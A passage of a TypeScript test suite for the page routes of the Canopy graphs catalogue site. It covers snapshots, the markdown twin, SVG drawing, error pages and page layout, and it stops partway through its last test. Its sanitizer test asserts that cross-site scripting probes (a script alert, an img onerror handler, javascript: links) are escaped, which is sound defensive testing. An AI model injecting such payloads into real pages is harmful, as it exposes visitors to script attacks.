// SPDX-License-Identifier: Apache-2.0
/**
 * The catalogue pages: route snapshots against a seeded index, the
 * markdown twin, the sanitizer, the SVG drawing, the cold-start 503 and
 * the page shell. Every test runs the indexer over a stub table into a
 * fresh in-memory KV, then renders with an empty upstream — no page may
 * reach GitHub.
 */
import { describe, expect, it, vi } from "vitest";
import { NOT_PAGE, handlePage } from "../src/pages/routes.js";
import worker from "../src/index.js";
import { linkAttrs } from "../src/pages/layout.js";
import { BLOCKED_HEADING, INDEXING_BODY, INDEXING_HEADING, COMMUNITY_GRAPHS_HEADING, COMMUNITY_NODES_HEADING, COPY_BUTTON, EMPTY_OFFICIAL_GRAPHS, EMPTY_OFFICIAL_NODES, HOME_TITLE, OFFICIAL_GRAPHS_HEADING, OFFICIAL_NODES_HEADING, REPORT_LABEL, REPORT_REPO_LABEL, SEARCH_BUTTON, SEARCH_LABEL, SITE_NAME, TITLE_SEPARATOR } from "../src/pages/copy.js";
import { REPORT_REPOSITORY_HREF, reportUrl } from "../src/pages/report.js";
import { blockedKey, type BlockedEntry } from "../src/blocked.js";
import { escapeHtml } from "../src/pages/md.js";
import { createGitHub } from "../src/github.js";
import { runIndexer } from "../src/indexer.js";
import { resetIndexMemo } from "../src/store.js";
import { FakeCache, FakeKV, dirBody, fakeFetch, fileBody, type Stub } from "./fakes.js";
import { EVIL_README_TEXT, FIVE_NODE_GRAPH_TEXT, PAGES_README_TEXT } from "./pages-fixture.js";
import { VALID_GRAPH_TEXT, VALID_NODE_TEXT } from "./documents-fixture.js";
import { communityStubs, flowSearchStubs, officialStubs, REPO_DIR, searchStubs } from "./stubs.js";

const ORIGIN = "https://graphs.univerlab.org";
const HTML = { "content-type": "text/html" };

// The plates seed their animated walk's fail edges from the clock, so a
// page's drawing varies per render — pin the clock once for this file and
// every route snapshot carries the same walk, fail detours and all.
vi.spyOn(Date, "now").mockReturnValue(1_700_000_000_000);

interface Options {
  stubs?: Stub[];
  accept?: string;
  env?: Record<string, string>;
  method?: string;
  /** Upstream answers for the request itself (analytics SQL, never GitHub). */
  requestStubs?: Stub[];
  /** Skip seeding: the cold start, before the first scheduled run. */
  cold?: boolean;
  /** Removal-list entries to seed after the index, before the request. */
  blocked?: BlockedEntry[];
}

/** Seed a fresh KV by running the indexer over the stub table. */
async function seeded(stubsToSeed: Stub[]): Promise<FakeKV> {
  const fake = fakeFetch(stubsToSeed);
  const kv = new FakeKV();
  const github = createGitHub({ fetchImpl: fake.fetchImpl, cache: new FakeCache() });
  await runIndexer({ github, index: kv, authenticated: false });
  return kv;
}

async function call(path: string, options: Options = {}): Promise<Response> {
  resetIndexMemo();
  const kv = options.cold === true ? new FakeKV() : await seeded(options.stubs ?? officialStubs());
  for (const entry of options.blocked ?? []) {
    const key = blockedKey(entry);
    if (key !== null) {
      await kv.put(key, JSON.stringify(entry));
    }
  }
  const fake = fakeFetch(options.requestStubs ?? []);
  const headers = new Headers();
  if (options.accept !== undefined) {
    headers.set("accept", options.accept);
  }
  const req = new Request(`${ORIGIN}${path}`, { method: options.method ?? "GET", headers });
  const answer = await handlePage(req, { ...options.env, INDEX: kv }, {
    fetchImpl: fake.fetchImpl,
    cache: new FakeCache(),
  });
  expect(answer).not.toBe(NOT_PAGE);
  if (options.requestStubs === undefined) {
    expect(fake.calls, "no page may reach upstream").toEqual([]);
  }
  return answer as unknown as Response;
}

describe("route snapshots", () => {
  it("renders / with the official listing first", async () => {
    const html = await (await call("/")).text();
    expect(html).toMatchSnapshot();
    expect(html).toContain(`<label class="sr-only" for="q">${SEARCH_LABEL}</label>`);
    expect(html).toContain(`<button type="submit">`);
    expect(html).toContain(`<span>${SEARCH_BUTTON}</span></button>`);
    expect(html).toContain(`<a href="/search?sort=top">`);
    expect(html).toContain(`<a href="/search?sort=new">`);
    // The search form lives in the page body, above the lists — never in
    // the header.
    const main = html.slice(html.indexOf(`<main class="look-col">`), html.indexOf(`</main>`));
    expect(main).toContain(`<form class="search"`);
    expect(main.indexOf(`<form class="search"`)).toBeLessThan(main.indexOf(`<ol class="index">`));
    const header = html.slice(html.indexOf(`<header class="site-header">`), html.indexOf(`</header>`));
    expect(header).not.toContain(`<form`);
  });

  it("renders /search with community results", async () => {
    expect(await (await call("/search?q=flow&sort=top", { stubs: searchStubs() })).text()).toMatchSnapshot();
  });

  it("renders /g/<slug> with the drawing and the install command", async () => {
    expect(await (await call("/g/hello-graph")).text()).toMatchSnapshot();
  });

  it("renders /g/<owner>/<repo>/<slug> with the community ref", async () => {
    const response = await call("/g/acme/things/flow", { stubs: searchStubs() });
    expect(await response.text()).toMatchSnapshot();
  });

  it("renders /n/<slug> with the one node", async () => {
    expect(await (await call("/n/hello-node")).text()).toMatchSnapshot();
  });

  it("renders /llms.txt with one line per document", async () => {
    expect(await (await call("/llms.txt")).text()).toMatchSnapshot();
  });
});

describe("the error-edges toggle", () => {
  it("offers the toggle with the embedded document on a graph page", async () => {
    const html = await (await call("/g/hello-graph")).text();
    expect(html).toContain(`<div class="plate-options">`);
    expect(html).toContain(`<label class="plate-error-toggle">`);
    expect(html).toContain(`<input type="checkbox" id="plate-error-edges">Show error edges</label>`);
    // The toggle rides above the drawing's columns; the figure keeps its
    // exact viewport hook.
    expect(html.indexOf(`plate-options`)).toBeLessThan(html.indexOf(`<div class="doc-cols">`));
    expect(html).toContain(`<figure class="plate" tabindex="0" data-plate>`);
    const script = /<script type="application\/json" data-plate-doc data-seed="(\d+)" data-marker="([^"]+)">([\s\S]*?)<\/script>/.exec(html);
    expect(script).not.toBeNull();
    const embedded = JSON.parse(script?.[3] ?? "") as { nodes: unknown[]; edges: unknown[] };
    expect(Array.isArray(embedded.nodes)).toBe(true);
    expect(Array.isArray(embedded.edges)).toBe(true);
    expect(embedded.nodes.length).toBeGreaterThan(0);
  });

  it("hides the toggle and the embedded document on a node page", async () => {
    const html = await (await call("/n/hello-node")).text();
    expect(html).not.toContain(`plate-error-edges`);
    expect(html).not.toContain(`data-plate-doc`);
  });
});

describe("the markdown twin", () => {
  it("answers Accept: text/markdown with the twin, README verbatim, no HTML", async () => {
    const response = await call("/g/hello-graph", { accept: "text/markdown" });
    expect(response.headers.get("content-type")).toBe("text/markdown; charset=utf-8");
    const twin = await response.text();
    expect(twin).toContain(PAGES_README_TEXT);
    expect(twin).toContain("canopy graph install hello-graph");
    expect(twin).not.toContain("<");
  });

  it("serves the twin for the listing routes too", async () => {
    for (const path of ["/", "/search?q=flow", "/n/hello-node"]) {
      const response = await call(path, { stubs: searchStubs(), accept: "text/markdown" });
      expect(response.headers.get("content-type"), path).toBe("text/markdown; charset=utf-8");
      expect(await response.text(), path).not.toContain("<");
    }
  });

  it("lists the sheet fields as a list, in title/list/install/README order", async () => {
    const twin = await (await call("/g/hello-graph", { accept: "text/markdown" })).text();
    for (const line of [
      "# hello-graph",
      "- Kind: graph",
      "- Name: hello-graph",
      "- Source: https://github.com/UniverLab/canopy-graphs",
      "- Stars: 7 stars",
      "- Nodes: agent 2 · check 1 · gate 1 · router 1",
      "- Edges: 5 edges · 1 fail",
      "- Agent nodes: build, docs",
      "## Install",
      "canopy graph install hello-graph",
      "## README",
    ]) {
      expect(twin).toContain(line);
    }
    // Title, then the list, then install, then the README — in that order.
    const order = ["# hello-graph", "- Kind:", "## Install", "## README"].map((part) => twin.indexOf(part));
    expect(order).toEqual([...order].sort((a, b) => a - b));
    expect(twin).not.toContain("<");
  });

  it("gives the node twin no graph sheet fields and no README when empty", async () => {
    const twin = await (await call("/n/hello-node", { accept: "text/markdown" })).text();
    expect(twin).toContain("- Kind: node");
    expect(twin).not.toContain("- Nodes:");
    expect(twin).not.toContain("- Edges:");
    expect(twin).not.toContain("## README");
  });

  it("ends the twins with the UniverLab privacy and terms links", async () => {
    const home = await (await call("/", { stubs: searchStubs(), accept: "text/markdown" })).text();
    const doc = await (await call("/g/hello-graph", { accept: "text/markdown" })).text();
    for (const [path, twin] of [["/", home], ["/g/hello-graph", doc]] as const) {
      expect(twin, path).toContain("## UniverLab");
      expect(twin, path).toContain("- [Privacy](https://univerlab.org/privacy/)");
      expect(twin, path).toContain("- [Terms](https://univerlab.org/terms/)");
      expect(twin, path).not.toContain("<");
      // The footer is the twin's last section, after its last line.
      expect(twin.trimEnd().endsWith("- [Terms](https://univerlab.org/terms/)"), path).toBe(true);
    }
  });
});

describe("the sanitizer", () => {
  it("lets no raw HTML through and marks links nofollow", async () => {
    const evil = officialStubs().map((stub) =>
      stub.url.endsWith("README.md") ? { ...stub, body: fileBody("graphs/hello-graph/README.md", EVIL_README_TEXT) } : stub,
    );
    const html = await (await call("/g/hello-graph", { stubs: evil })).text();
    // Scope to the rendered README: the colophon below carries real images.
    const readme = html.slice(html.indexOf(`<div class="readme">`), html.indexOf(`</main>`));
    // The tags survive only as escaped text, never as markup.
    expect(readme).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
    expect(readme).toContain("&lt;img src=x onerror=");
    expect(readme).not.toContain("<img");
    expect(readme).not.toContain("<b>");
    expect(readme).not.toContain('onerror="alert');
    expect(readme).not.toContain('href="javascript:');
    expect(readme).toContain(`<a href="https://example.com/page?a=1&amp;b=2" rel="nofollow">`);
  });
});

describe("the plate drawing", () => {
  it("draws the five nodes as Canopy shapes in the viewport, horizontal only", async () => {
    const html = await (await call("/g/hello-graph")).text();
    expect(html).toMatchSnapshot();
    // The figure holds the one horizontal plate at every size: no
    // vertical twin anywhere, on the page or in the stylesheet.
    expect(html).toContain(`<figure class="plate" tabindex="0" data-plate>`);
    expect(html).toContain(`<svg class="plate-svg plate-h"`);
    expect(html).not.toContain("plate-v");
    // The viewport's client rides deferred with no inline bootstrap; the
    // figure scrolls at scale 1 until it mounts.
    expect(html).toContain(`<script src="/look/plate.js" defer></script>`);
    expect(html).toMatch(/figure\.plate \{[^}]*max-width: 100%;[^}]*overflow: auto;/);
    expect(html).toMatch(/figure\.plate\.is-live \{[^}]*overflow: hidden;[^}]*touch-action: none;/);
    // Below the datasheet breakpoint the viewport is full width and
    // 60svh; above it the row stretches plate and sheet to one height.
    expect(html).toMatch(/\.doc-cols figure\.plate \{[^}]*width: 100%;[^}]*height: 60svh;[^}]*min-height: 320px;/);
    expect(html).toMatch(/@media \(min-width: 1024px\) \{[\s\S]*\.doc-cols \{ flex-direction: row; align-items: stretch; \}/);
    expect(html).toMatch(/\.doc-cols figure\.plate \{ flex: 1; min-width: 0; width: auto; height: auto; min-height: 420px; \}/);
    // Live in one column, the viewport follows the drawing's proportions
    // between 200 px and 60svh; beside the datasheet it stretches again.
    expect(html).toMatch(/\.doc-cols figure\.plate\.is-live \{[^}]*height: auto;[^}]*aspect-ratio: var\(--plate-ratio, auto\);[^}]*min-height: 200px;[^}]*max-height: 60svh;/);
    expect(html).toMatch(/\.doc-cols figure\.plate\.is-live \{ aspect-ratio: auto; min-height: 420px; max-height: none; \}/);
    // One labelled shape per node: agents are circles, checks rounded
    // squares, gates and routers diamonds — the router has its own shape.
    for (const label of ["build", "test", "gate", "triage", "docs"]) {
      expect(html).toContain(`>${label}</text>`);
    }
    for (const shape of [
      `class="node shape-agent" data-name="build"`,
      `class="node shape-check" data-name="test"`,
      `class="node shape-gate" data-name="gate"`,
      `class="node shape-router" data-name="triage"`,
      `class="node shape-agent" data-name="docs"`,
    ]) {
      expect(html).toContain(shape);
    }
    // Edges follow the conditions: one red fail arc back, four teal
    // passes (the always and the route read as pass), no error, a
    // labelled svg.
    expect((html.match(/class="edge fail"/g) ?? [])).toHaveLength(1);
    expect((html.match(/class="edge pass"/g) ?? [])).toHaveLength(4);
    expect(html).not.toContain(`class="edge error"`);
    expect(html).toContain(`role="img"`);
    expect(html).toContain(`<title>hello-graph</title>`);
    expect(html).toContain(`<desc>Nodes in order: build, test, gate, triage, docs.</desc>`);
    // The walking token rides the main pass chain and rests without motion.
    expect(html).toContain(`<circle class="token"`);
    expect(html).toContain(`prefers-reduced-motion`);
  });
});

describe("the cold start", () => {
  it("answers every data route with the indexing 503 before the first run", async () => {
    for (const path of ["/", "/search?q=flow", "/g/hello-graph", "/n/hello-node"]) {
      const response = await call(path, { cold: true });
      expect(response.status, path).toBe(503);
      expect(response.headers.get("retry-after"), path).toBe("120");
      const body = await response.text();
      expect(body, path).toContain(INDEXING_HEADING);
      expect(body, path).toContain(INDEXING_BODY);
      expect(body, path).not.toContain("stack");
    }
    // llms.txt is plain text, so its cold answer carries only the message.
    const llms = await call("/llms.txt", { cold: true });
    expect(llms.status).toBe(503);
    expect(llms.headers.get("retry-after")).toBe("120");
    expect(await llms.text()).toBe(`${INDEXING_BODY}\n`);
  });

  it("answers the indexing twin as markdown when asked", async () => {
    const response = await call("/g/hello-graph", { cold: true, accept: "text/markdown" });
    expect(response.status).toBe(503);
    expect(response.headers.get("content-type")).toBe("text/markdown; charset=utf-8");
    expect(await response.text()).toContain(INDEXING_BODY);
  });

  it("answers a missing official graphs folder with the empty official home, not the indexing page", async () => {
    const response = await call("/", {
      stubs: [{ url: `${REPO_DIR}/contents/graphs`, status: 404, body: {} }],
    });
    expect(response.status).toBe(200);
    const html = await response.text();
    expect(html).toContain(EMPTY_OFFICIAL_GRAPHS);
    expect(html).toContain(EMPTY_OFFICIAL_NODES);
    expect(html).not.toContain(INDEXING_HEADING);
    // The rest of the home keeps working: search box and the two tabs.
    expect(html).toContain(`<label class="sr-only" for="q">${SEARCH_LABEL}</label>`);
    expect(html).toContain(`<a href="/search?sort=top">`);
  });

  it("answers an unreadable upstream body with the calm page, never a crash", async () => {
    const response = await call("/g/hello-graph", {
      stubs: [{ url: `${REPO_DIR}/contents/graphs/hello-graph/graph.json`, status: 200, text: "<html>portal</html>", headers: HTML }],
    });
    // The indexer drops an unreadable body, so the page finds no document.
    expect(response.status).toBe(404);
    expect(await response.text()).toContain("Not found");
  });

  it("answers a missing document with a calm 404", async () => {
    const response = await call("/g/nope", { stubs: [{ url: `${REPO_DIR}/contents/graphs/nope`, status: 404, body: {} }] });
    expect(response.status).toBe(404);
    expect(await response.text()).toContain("Not found");
  });
});

describe("the page shell", () => {
  it("dresses the page in the Canopy look kit: surface, faces, honeycomb and colophon", async () => {
    const html = await (await call("/g/hello-graph")).text();
    // The Canopy surface and the kit's three stylesheets, from their folders.
    expect(html).toContain(`<html lang="en" data-surface="tui">`);
    expect(html).toContain(`<link rel="stylesheet" href="/look/tokens.css">`);
    // The warm neutral overrides ride right after the kit's tokens, on
    // every graphs page; the remote app never loads them.
    const warm = html.indexOf(`<link rel="stylesheet" href="/look/theme-warm.css">`);
    expect(warm).toBeGreaterThan(html.indexOf(`<link rel="stylesheet" href="/look/tokens.css">`));
    expect(html).toContain(`<link rel="stylesheet" href="/look/fonts/fonts.css">`);
    expect(html).toContain(`<link rel="stylesheet" href="/look/colophon/colophon.css">`);
    // The honeycomb: a hidden host and the kit's bundle behind the content.
    expect(html).toContain(`<div class="fondo" id="fondo" aria-hidden="true"></div>`);
    expect(html).toContain(`<script src="/look/fondo.js" defer></script>`);
    expect(html).toContain(`mountCanopyBackground`);
    expect(html).toContain(`/look/fondo/assets/`);
    expect(html).toContain(`<main class="look-col">`);
    // The kit's variables, and both of its faces, drive the page stylesheet.
    expect(html).toContain("background: var(--bg-deep)");
    expect(html).toContain("color: var(--surface-ink)");
    expect(html).toContain("font-family: var(--font-body)");
    expect(html).toContain("font-family: var(--font-mono)");
    expect(html).toContain("font-family: var(--font-display)");
    expect(html).toContain("var(--radius-card)");
    // The stage and the meaning tints, from the kit — and no teal fill
    // anywhere in the catalogue (Star is an info block, not a CTA).
    expect(html).toContain("background: var(--stage-bg)");
    expect(html).toContain("background: var(--tint-info)");
    expect(html).not.toContain("var(--cta-gradient)");
    expect(html).not.toContain("var(--accent)");
    // The header banner links home, and nothing in the header points at
    // the Canopy landing any more — that link lives in the colophon only.
    expect(html).toContain(`<a class="banner-home" href="/" aria-label="Canopy graphs, home">`);
    expect(html).toContain(`class="look-banner-header look-banner-header-graphs"`);
    expect(html).toContain(`viewBox="0 0 58 22"`);
    expect(html).toContain(`role="img" aria-label="Canopy graphs"`);
    const header = html.slice(html.indexOf(`<header class="site-header">`), html.indexOf(`</header>`));
    expect(header).not.toContain("univerlab.org/canopy");
    const footer = html.slice(html.indexOf(`<footer class="look-colophon">`), html.indexOf(`</footer>`));
    expect(footer).toContain(`<div class="frieze">`);
    expect(footer).toContain("Part of UniverLab · EXP-001 Canopy graphs");
    expect(footer).toContain(`/look/colophon/frieze-960.avif`);
    expect(footer).toContain(`/look/colophon/frieze-1920.avif`);
    expect(footer).toContain(
      `<a class="seal" href="https://github.com/UniverLab/univerlab" target="_blank" rel="noopener noreferrer" aria-label="UniverLab website repository"><svg width="24" height="24" viewBox="0 0 500 500"`,
    );
    expect(footer).not.toContain("sello-lacre");
    expect(footer).toContain(`<p class="colophon-label foot-head">UniverLab</p>`);
    expect(footer).toContain(`Artifact conceived and forged at <a href="https://univerlab.org"`);
    // The colophon's UniverLab links carry the shared list with Transparency
    // last before the lab's privacy and terms.
    expect(footer).toContain(`href="https://univerlab.org/canopy/"`);
    expect(footer).toContain(`href="https://univerlab.org/"`);
    expect(footer).toContain(`href="https://github.com/UniverLab/canopy-web"`);
    expect(footer).toContain(`href="/transparency">Transparency</a>`);
    expect(footer).toContain(`href="https://univerlab.org/privacy/"`);
    expect(footer).toContain(`href="https://univerlab.org/terms/"`);
    const navOrder = [
      `href="https://univerlab.org/canopy/"`,
      `href="https://univerlab.org/"`,
      `href="https://github.com/UniverLab/canopy-web"`,
      `href="/transparency"`,
      `href="https://univerlab.org/privacy/"`,
      `href="https://univerlab.org/terms/"`,
    ].map((href) => footer.indexOf(href));
    expect(navOrder.every((idx) => idx > -1)).toBe(true);
    expect(navOrder).toEqual([...navOrder].sort((a, b) => a - b));
    // The day/night toggle is gone: the Canopy page is a dark surface.
    expect(html).not.toContain("theme-toggle");
    expect(html).not.toContain("localStorage");
    expect(html).not.toContain("getHours");
    // Accessibility and weight: no framework, real buttons, reduced motion.
    expect(html).toContain("prefers-reduced-motion");
    expect(html).toContain(":focus-visible { outline: 2px solid var(--teal)");
    expect(html).toMatch(/<button type="button" class="copy" data-copy="canopy graph install hello-graph"/);
    expect(html).toContain(COPY_BUTTON);
    expect(html).toContain(`aria-label="Copy the install command to the clipboard"`);
    expect(html).not.toContain("react");
    expect(html.length).toBeLessThan(150_000);
  });

  it("gives every listing page one h1 hero", async () => {
    const home = await (await call("/")).text();
    expect(home).toMatch(/<h1 class="index-title">A catalogue of Canopy graphs and nodes\.<\/h1>/);
    const search = await (await call("/search?q=flow&sort=top", { stubs: searchStubs() })).text();
    expect(search).toContain(`<h1 class="index-title">Results for “flow”</h1>`);
    expect(search).not.toMatch(/<h1>.*<\/h1>[\s\S]*<h1>/);
  });

  it("shows stars, the repo link and the agent nodes in the datasheet", async () => {
    const html = await (await call("/g/hello-graph", {
      env: { CF_ACCOUNT_ID: "acct", CF_ANALYTICS_TOKEN: "tok" },
      requestStubs: [
        { url: "analytics_engine/sql", status: 200, body: { data: [{ index: "UniverLab/canopy-graphs/graph/hello-graph", count: 12 }] } },
      ],
    })).text();
    expect(html).toMatch(/<dt>Stars<\/dt><dd><svg[\s\S]*?<\/svg> 7 stars<\/dd>/);
    expect(html).toMatch(
      /<a class="button" href="https:\/\/github.com\/UniverLab\/canopy-graphs" target="_blank" rel="noopener noreferrer"><svg[\s\S]*?<\/svg><span>Star on GitHub<\/span><\/a>/,
    );
    // The GitHub source leaves the site too, in a new tab.
    expect(html).toContain(
      `<a href="https://github.com/UniverLab/canopy-graphs" target="_blank" rel="noopener noreferrer">`,
    );
    expect(html).toContain("<dt>Agent nodes</dt><dd>build, docs</dd>");
    expect(html).toContain("<dt>Nodes</dt><dd>agent 2 · check 1 · gate 1 · router 1</dd>");
    expect(html).toContain("<dt>Edges</dt><dd>5 edges · 1 fail</dd>");
  });

  it("installs the node page by its node ref and draws the one node", async () => {
    const html = await (await call("/n/hello-node")).text();
    expect(html).toContain("canopy node install hello-node");
    expect(html).toContain(`<figure class="plate" tabindex="0" data-plate>`);
    expect(html).toContain(`<g class="node shape-agent" data-name="hello-node"`);
    expect(html).toContain(`<title>hello-node</title>`);
  });

  it("gives the community graph the owner/repo/slug ref", async () => {
    const html = await (await call("/g/acme/things/flow", { stubs: searchStubs() })).text();
    expect(html).toContain("canopy graph install acme/things/flow");
    expect(html).toMatch(
      /<a class="button" href="https:\/\/github.com\/acme\/things" target="_blank" rel="noopener noreferrer"><svg[\s\S]*?<\/svg><span>Star on GitHub<\/span><\/a>/,
    );
  });

  it("serves the short official form and the long one identically", async () => {
    const long = await call("/g/UniverLab/canopy-graphs/hello-graph");
    const html = await long.text();
    expect(html).toContain("canopy graph install hello-graph");
  });

  it("keeps the gap between a button's icon and its label", async () => {
    const html = await (await call("/g/hello-graph")).text();
    // The shared rule lays icon buttons out as a flex row with a gap.
    expect(html).toContain(
      ".copy, .search button, .site-nav a, .button { display: inline-flex; align-items: center; gap: 0.4rem; }",
    );
    // The standalone .button rule must not redeclare display: anything here
    // wins by cascade and collapses the gap. Anchored to the line start —
    // the shared rule above also ends in ".button {".
    const standalone = /^\.button \{[^}]*\}/m.exec(html)?.[0] ?? "";
    expect(standalone).not.toBe("");
    expect(standalone).not.toMatch(/display\s*:/);
  });
});

describe("the technical index", () => {
  it("renders graphs as compact rows with the summary, node count and the install box", async () => {
    const html = await (await call("/")).text();
    expect(html).toContain(`<ol class="graph-list">`);
    expect(html).toContain(`<li class="graph-row">`);
    expect(html).not.toContain(`doc-list`);
    expect(html).toContain(`<a class="graph-name" href="/g/hello-graph">hello-graph</a>`);
    // One row per graph: the name, the one-line summary, the node count,
    // and the install command with its copy button at the end of the row.
    expect(html).toMatch(/<span class="graph-summary">[^<]*<\/span>/);
    expect(html).toContain(`<span class="graph-meta">5 nodes</span>`);
    expect(html).toContain(`<code>canopy graph install hello-graph</code>`);
    expect(html).toMatch(/<span class="graph-install"><code>canopy graph install hello-graph<\/code><button type="button" class="copy"/);
    // No per-row official badge: the section heading says which list this is.
    const graphRows = [...html.matchAll(/<li class="graph-row">([\s\S]*?)<\/li>/g)];
    expect(graphRows.length).toBeGreaterThan(0);
    for (const row of graphRows) {
      expect(row[1]).not.toContain("badge-official");
    }
    // The summary truncates to a single line with an ellipsis.
    expect(html).toMatch(/\.graph-summary \{[^}]*white-space: nowrap;[^}]*text-overflow: ellipsis;/);
    // Rows are separated by a rule, with no card background.
    expect(html).toMatch(/li\.graph-row \{[^}]*border-bottom: 1px solid var\(--surface-line\);/);
    expect(html).not.toMatch(/li\.graph-row \{[^}]*background:/);
    // Nodes keep their detailed rows beside the compact graph lists.
    expect(html).toContain(`<ol class="index">`);
    expect(html).toContain(`<a class="row-name" href="/n/hello-node">hello-node</a>`);
    expect(html).toContain(`<code>canopy node install hello-node</code>`);
  });

  it("heads the home graph lists Official and Community, as mono uppercase kickers", async () => {
    const html = await (await call("/")).text();
    expect(html).toContain(`<h2 class="kicker">${OFFICIAL_GRAPHS_HEADING}</h2>`);
    expect(html).toContain(`<h2 class="kicker">${OFFICIAL_NODES_HEADING}</h2>`);
    expect(html).toContain(`<h2 class="kicker">Official</h2>`);
    expect(html).not.toContain(`<h2 class="kicker">Official graphs</h2>`);
    expect(html).toMatch(/\.kicker \{[^}]*text-transform: uppercase;/);
  });

  it("lists community documents under Community graphs and Community nodes", async () => {
    const withNode = searchStubs().map((stub) =>
      stub.url === "repos/acme/things/git/trees/main"
        ? {
          ...stub,
          body: {
            tree: [
              { path: "graphs/flow/graph.json", type: "blob" },
              { path: "nodes/cool-node/node.json", type: "blob" },
            ],
          },
        }
        : stub,
    );
    const coolNode = JSON.stringify({ ...(JSON.parse(VALID_NODE_TEXT) as Record<string, unknown>), name: "cool-node" });
    const stubs = [
      ...withNode,
      { url: "repos/acme/things/contents/nodes/cool-node/node.json", status: 200, body: fileBody("nodes/cool-node/node.json", coolNode) },
      { url: "repos/acme/things/contents/nodes/cool-node/README.md", status: 404, body: {} },
    ];
    const html = await (await call("/", { stubs })).text();
    expect(html).toContain(`<h2 class="kicker">${COMMUNITY_GRAPHS_HEADING}</h2>`);
    expect(html).toContain(`<h2 class="kicker">${COMMUNITY_NODES_HEADING}</h2>`);
    expect(html).toContain(`<a class="graph-name" href="/g/acme/things/flow">hello-graph</a>`);
    expect(html).toContain(`<a class="row-name" href="/n/acme/things/cool-node">cool-node</a>`);
    // Community sections follow the official lists, in kind order.
    const order = [OFFICIAL_GRAPHS_HEADING, OFFICIAL_NODES_HEADING, COMMUNITY_GRAPHS_HEADING, COMMUNITY_NODES_HEADING]
      .map((heading) => html.indexOf(heading));
    expect(order).toEqual([...order].sort((a, b) => a - b));
    const twin = await (await call("/", { stubs, accept: "text/markdown" })).text();
    expect(twin).toContain(`## ${COMMUNITY_GRAPHS_HEADING}`);
    expect(twin).toContain(`## ${COMMUNITY_NODES_HEADING}`);
  });

  it("shows no community section when nothing community is indexed", async () => {
    const html = await (await call("/")).text();
    expect(html).not.toContain(`<h2 class="kicker">${COMMUNITY_GRAPHS_HEADING}</h2>`);
    expect(html).not.toContain(`<h2 class="kicker">${COMMUNITY_NODES_HEADING}</h2>`);
    const twin = await (await call("/", { accept: "text/markdown" })).text();
    expect(twin).not.toContain(`## ${COMMUNITY_GRAPHS_HEADING}\n`);
    expect(twin).not.toContain(`## ${COMMUNITY_NODES_HEADING}`);
  });

  it("marks the active tab underlined, with aria-current", async () => {
    const html = await (await call("/search?q=flow&sort=new", { stubs: searchStubs() })).text();
    expect(html).toContain(`<a href="/search?q=flow&sort=new" aria-current="page">New</a>`);
    expect(html).toContain(`<a href="/search?q=flow&sort=top">Top</a>`);
  });

  it("shows last updated and the ref the page was read from", async () => {
    const stubs = officialStubs().map((stub) =>
      stub.url === REPO_DIR
        ? { ...stub, body: { stargazers_count: 7, updated_at: "2026-10-27T08:00:00Z", default_branch: "main" } }
        : stub,
    );
    const home = await (await call("/", { stubs })).text();
    expect(home).toContain(`<time class="row-meta" datetime="2026-10-27">2026-10-27</time>`);
    const doc = await (await call("/g/hello-graph", { stubs })).text();
    expect(doc).toContain(`<dt>Ref</dt><dd>main</dd>`);
    const twin = await (await call("/g/hello-graph", { stubs, accept: "text/markdown" })).text();
    expect(twin).toContain(`- Ref: main`);
  });

  it("dots the harnesses a document runs on, on the page and the plate", async () => {
    const harnessed = JSON.stringify({
      ...JSON.parse(FIVE_NODE_GRAPH_TEXT),
      nodes: [
        { name: "build", kind: "agent", position: 1, config: { platform: "claude" } },
        { name: "test", kind: "check", position: 2, config: {} },
        { name: "gate", kind: "gate", position: 3, config: {} },
        { name: "triage", kind: "router", position: 4, config: {} },
        { name: "docs", kind: "agent", position: 5, config: { model: "codex-mini" } },
      ],
    });
    const stubs = officialStubs().map((stub) =>
      stub.url.endsWith("hello-graph/graph.json")
        ? { ...stub, body: fileBody("graphs/hello-graph/graph.json", harnessed) }
        : stub,
    );
    const home = await (await call("/", { stubs })).text();
    // The compact graph rows carry no harness dots; the document page does.
    expect(home).not.toContain(`aria-label="harnesses: claude, codex"`);
    const doc = await (await call("/g/hello-graph", { stubs })).text();
    expect(doc).toContain(`style="--nc:#d97757"`);
    expect(doc).toContain(`>claude</text>`);
    expect(doc).toContain(`>codex</text>`);
  });
});

describe("the header band", () => {
  it("holds the banner home link and Publish/Patterns/Source over the honeycomb, and no form", async () => {
    const html = await (await call("/")).text();
    const header = html.slice(html.indexOf(`<header class="site-header">`), html.indexOf(`</header>`));
    expect(header).toContain(`<a class="banner-home" href="/" aria-label="Canopy graphs, home">`);
    expect(header).not.toContain(`<form`);
    // Publish wears the upload arrow, Source the GitHub mark. Each link
    // carries its label as aria-label and title too, so the word
    // survives the phone media query that hides the span.
    expect(header).not.toContain(`/editor`);
    expect(header).toMatch(/<a href="\/publish" aria-label="Publish" title="Publish"><svg[\s\S]*?<\/svg><span>Publish<\/span><\/a>/);
    expect(header).toMatch(
      /<a href="https:\/\/github.com\/UniverLab\/canopy-web" target="_blank" rel="noopener noreferrer" aria-label="Source" title="Source"><svg[\s\S]*?<\/svg><span>Source<\/span><\/a>/,
    );
    expect(header).toContain(`<div class="fondo" id="fondo" aria-hidden="true"></div>`);
    // The band is at least 200 px on desktop, 160 px on mobile, clipping
    // the honeycomb; the desktop floor is content-driven so the stacked
    // banner and nav rows fit.
    expect(html).toMatch(/\.site-header \{[^}]*height: 160px;[^}]*overflow: hidden;/);
    expect(html).toMatch(/@media \(min-width: 640px\) \{[\s\S]*\.site-header \{ min-height: 200px; \}/);
  });

  it("holds the current query in the search box, in the page body", async () => {
    const html = await (await call("/search?q=flow&sort=top", { stubs: searchStubs() })).text();
    expect(html).toContain(`<input id="q" name="q" type="search" value="flow"`);
    const main = html.slice(html.indexOf(`<main class="look-col">`), html.indexOf(`</main>`));
    expect(main).toContain(`<form class="search"`);
    const header = html.slice(html.indexOf(`<header class="site-header">`), html.indexOf(`</header>`));
    expect(header).not.toContain(`<form`);
  });

  it("shows no search box on pages that are not home or search", async () => {
    for (const path of ["/g/hello-graph", "/n/hello-node", "/publish", "/patterns"]) {
      const html = await (await call(path, { stubs: searchStubs() })).text();
      expect(html, path).not.toContain(`<form class="search"`);
    }
  });
});

describe("the link helper", () => {
  it("opens an outside URL in a new tab, safely", () => {
    expect(linkAttrs("https://github.com/UniverLab/canopy-web")).toBe(
      ` target="_blank" rel="noopener noreferrer"`,
    );
    expect(linkAttrs("https://univerlab.org/canopy/")).toBe(
      ` target="_blank" rel="noopener noreferrer"`,
    );
  });

  it("keeps an extra rel in front on an outside URL", () => {
    expect(linkAttrs("https://example.com/agents", "nofollow")).toBe(
      ` target="_blank" rel="nofollow noopener noreferrer"`,
    );
